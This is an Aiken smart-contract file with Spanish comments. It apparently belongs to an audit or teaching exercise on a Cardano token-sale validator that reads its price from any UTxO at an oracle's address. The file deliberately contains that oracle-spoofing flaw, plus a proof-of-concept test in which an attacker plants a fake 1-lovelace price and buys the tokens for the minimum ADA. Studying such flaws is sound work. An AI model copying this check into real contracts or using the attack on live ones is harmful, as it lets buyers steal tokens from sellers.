// Para encontrar el precio, el validator acepta cualquier reference input que
// esté en la dirección del oráculo. Pero mandar un UTxO a una dirección de script no
// ejecuta ese script, así que cualquiera puede crear ahí un UTxO con el datum que quiera.
// Y quien elige los reference inputs es quien arma la tx:

// Asumimos que la tx gasta un solo UTxO de la venta (para evitar consideraciones por double satisfaction)

use aiken/collection/list
use aiken/fuzz
use cardano/address.{Script, VerificationKey}
use cardano/assets
use cardano/transaction.{
  InlineDatum, Input, Output, OutputReference, Transaction, find_input,
}
use types.{Price, Sale}

// El token que se vende .
pub const token_policy: ByteArray = #"70c0"

pub const token_name: ByteArray = "TKN"

// Buscamos el primer utxo que apunte al adress del oráculo
// Acá está parte del problema, ya que vamos a tomar cualquiera que tenga la dirección como oráculo válido
pub fn oracle_price(oracle: ByteArray, refs: List<Input>) -> Int {
  expect Some(ref) =
    list.find(
      refs,
      fn(i) { (i.output.address.payment_credential == Script(oracle))? },
    )
  expect InlineDatum(data) = ref.output.datum
  expect price: Price = data
  price.lovelace_per_token
}

/// Lovelace que la tx le paga al vendedor, sumando todos los outputs
pub fn paid_to(seller: ByteArray, outputs: List<Output>) -> Int {
  list.foldl(
    outputs,
    0,
    fn(o, total) {
      if o.address.payment_credential == VerificationKey(seller) {
        total + assets.lovelace_of(o.value)
      } else {
        total
      }
    },
  )
}

pub fn can_buy(
  oracle: ByteArray,
  sale: Sale,
  utxo: OutputReference,
  tx: Transaction,
) -> Bool {
  expect Some(input) = find_input(tx.inputs, utxo)
  let quantity =
    assets.quantity_of(input.output.value, token_policy, token_name)
  let price = oracle_price(oracle, tx.reference_inputs)
  (paid_to(sale.seller, tx.outputs) >= quantity * price)?
}

/// `oracle` es el hash del script donde vive el utxo del precio
validator sale_vulnerable(oracle: ByteArray) {
  spend(
    datum: Option<Sale>,
    _redeemer: Data,
    utxo: OutputReference,
    self: Transaction,
  ) {
    expect Some(sale) = datum
    can_buy(oracle, sale, utxo, self)
  }

  else(_) {
    fail
  }
}

// ---------------------------------------------------------------------------
// Helpers de test
// ---------------------------------------------------------------------------

const oracle_hash: ByteArray = #"0a0a"

const sale_hash: ByteArray = #"5e11"

const seller: ByteArray = #"5e5e"

const buyer: ByteArray = #"c0c0"

// Cantidad de tokens q se vende
const quantity: Int = 100

/// El precio "honesto" del oráculo por token. En lovelaces.
const real_price: Int = 10_000_000

/// El precio que planta el atacante: 1 lovelace por token.
const fake_price: Int = 1

const min_ada: Int = 2_000_000

//Todo esto arbitrario
const tx_id: ByteArray =
  #"0000000000000000000000000000000000000000000000000000000000000000"

/// Id de la tx que armó el operador al publicar el precio.
const operator_tx: ByteArray =
  #"0000000000000000000000000000000000000000000000000000000000000001"

/// Id de la tx que armó el atacante para plantar su UTxO.
const attacker_tx: ByteArray =
  #"0000000000000000000000000000000000000000000000000000000000000bad"

fn sale_ref() -> OutputReference {
  OutputReference { transaction_id: tx_id, output_index: 0 }
}

/// El UTxO de la venta: 100 TKN (más 2 ADA de min-ADA) en la dirección del script.
fn sale_input() -> Input {
  Input {
    output_reference: sale_ref(),
    output: Output {
      address: address.from_script(sale_hash),
      value: assets.from_lovelace(min_ada)
        //min_ada
        |> assets.add(token_policy, token_name, quantity),
      datum: InlineDatum(Sale { seller }),
      reference_script: None,
    },
  }
}

/// Un UTxO en la dirección del oráculo con el precio dado, creado por la tx `created_in`.
/// Lo único que distingue al del operador del plantado es esa referencia, y el
/// validator no la mira (tampoco podría: no sabe qué tx es "la del operador").
fn oracle_input(created_in: ByteArray, price: Int) -> Input {
  Input {
    output_reference: OutputReference {
      transaction_id: created_in,
      output_index: 0,
    },
    output: Output {
      address: address.from_script(oracle_hash),
      value: assets.from_lovelace(min_ada),
      datum: InlineDatum(Price { lovelace_per_token: price }),
      reference_script: None,
    },
  }
}

fn payment(a: ByteArray, lovelace: Int) -> Output {
  Output {
    address: address.from_verification_key(a),
    value: assets.from_lovelace(lovelace),
    datum: transaction.NoDatum,
    reference_script: None,
  }
}

/// La tx de compra: gasta la venta, lee `oracle` y le paga `amount` al vendedor.
fn buy_tx(oracle: Input, amount: Int) -> Transaction {
  Transaction {
    ..transaction.placeholder,
    inputs: [sale_input()],
    reference_inputs: [oracle],
    outputs: [payment(seller, amount), payment(buyer, min_ada)],
    extra_signatories: [buyer],
  }
}

// ---------------------------------------------------------------------------
// Tests: comportamiento legítimo
// ---------------------------------------------------------------------------
// Comentados para que las salidas de aiken check no tengan ruido: sirvieron para
// verificar el modelo. La compra legítima la sigue cubriendo cost_legit_buy.

// test buy_at_real_price_is_approved() {
//   let tx = buy_tx(oracle_input(operator_tx, real_price), quantity * real_price)
//   can_buy(oracle_hash, Sale { seller }, sale_ref(), tx)
// }

// test underpaying_is_rejected() {
//   let tx =
//     buy_tx(oracle_input(operator_tx, real_price), quantity * real_price - 1)
//   !can_buy(oracle_hash, Sale { seller }, sale_ref(), tx)
// }

// ---------------------------------------------------------------------------
// PoC: oráculo plantado
// ---------------------------------------------------------------------------
// Paso 1 (otra tx, antes): el atacante crea un output en la dirección del oráculo,
// con datum Price { lovelace_per_token: 1 }. Crear un output no ejecuta el script
// del oráculo, así que el ledger no lo frena.
//
// Paso 2 (esta tx): gasta la venta y pone como reference input SOLO su UTxO, no el
// del operador. El validator lee precio 1 y exige 100 × 1 = 100 lovelace. El
// atacante paga lo mínimo que acepta el ledger (2 ADA) y se lleva todo a un valor menor de lo qu debería

test poc_planted_oracle_is_approved() {
  let planted = oracle_input(attacker_tx, fake_price)
  let tx = buy_tx(planted, min_ada)
  let approved = can_buy(oracle_hash, Sale { seller }, sale_ref(), tx)
  // Con el oráculo real, ese mismo pago se rechaza: el bug es solo el precio leído.
  let with_real =
    can_buy(
      oracle_hash,
      Sale { seller },
      sale_ref(),
      buy_tx(oracle_input(operator_tx, real_price), min_ada),
    )
  approved && !with_real
}

// ---------------------------------------------------------------------------
// Property test (punto 6)
// ---------------------------------------------------------------------------
// Propiedad: para CUALQUIER precio falso menor al real y CUALQUIER sello falso
// (ningún token, o un "ORACLE" de otra policy), un UTxO plantado en la dirección
// del oráculo no fija el precio: pagando lo que pide el precio falso, la compra se
// rechaza. El oráculo real también está en los reference inputs, después del
// plantado, para que la tx no falle simplemente por no encontrar precio.

/// (precio falso, sello del plantado). El sello es None o un policy id de 28 bytes,
/// como uno real; nunca coincide con el del NFT verdadero.
fn attack() -> Fuzzer<(Int, Option<ByteArray>)> {
  fuzz.both(
    fuzz.int_between(0, real_price - 1),
    fuzz.option(fuzz.bytearray_fixed(28)),
  )
}

/// Lo que paga el atacante: lo que pide el precio falso, con el piso del min-ADA.
fn attacker_payment(price: Int) -> Int {
  if quantity * price > min_ada {
    quantity * price
  } else {
    min_ada
  }
}

/// Le agrega a un UTxO del oráculo un "ORACLE" de la policy `seal` (None: nada).
/// En el vulnerable el sello no importa (no lo mira); se agrega igual para que los
/// UTxOs sean los mismos que en sale_fixed.
fn with_seal(base: Input, seal: Option<ByteArray>) -> Input {
  when seal is {
    Some(p) ->
      Input {
        ..base,
        output: Output {
          ..base.output,
          value: assets.add(base.output.value, p, "ORACLE", 1),
        },
      }
    None -> base
  }
}

fn planted(price: Int, seal: Option<ByteArray>) -> Input {
  with_seal(oracle_input(attacker_tx, price), seal)
}

/// Contra este validator la propiedad NO vale. Está marcada `fail`: en un property
/// test eso significa que CADA caso generado tiene que fallar, o sea, que el ataque
/// se aprueba para todo precio y todo sello generados [after 100 tests]. Así
/// `aiken check` queda en verde y el test documenta el bug. Sin `fail`, aiken
/// encuentra el contraejemplo (0, None) en el primer intento (outputs/generate.sh
/// corre esa versión).
test prop_planted_oracle_does_not_set_price(a via attack()) fail {
  let (price, seal) = a
  let tx =
    Transaction {
      ..buy_tx(planted(price, seal), attacker_payment(price)),
      reference_inputs: [
        planted(price, seal),
        oracle_input(operator_tx, real_price),
      ],
    }
  !can_buy(oracle_hash, Sale { seller }, sale_ref(), tx)
}

// ---------------------------------------------------------------------------
// Costo del validator (para comparar con sale_fixed)
// ---------------------------------------------------------------------------
// La tx es un `const`: Aiken la evalúa al compilar, así que el test mide solo
// can_buy, no la construcción de la tx. Es la misma tx que en sale_fixed:
// el oráculo real lleva su NFT (el vulnerable no lo mira, pero en la cadena está).
const legit_tx: Transaction =
  buy_tx(
    with_seal(oracle_input(operator_tx, real_price), Some(#"0f0f")),
    quantity * real_price,
  )

test cost_legit_buy() {
  can_buy(oracle_hash, Sale { seller }, sale_ref(), legit_tx)
}
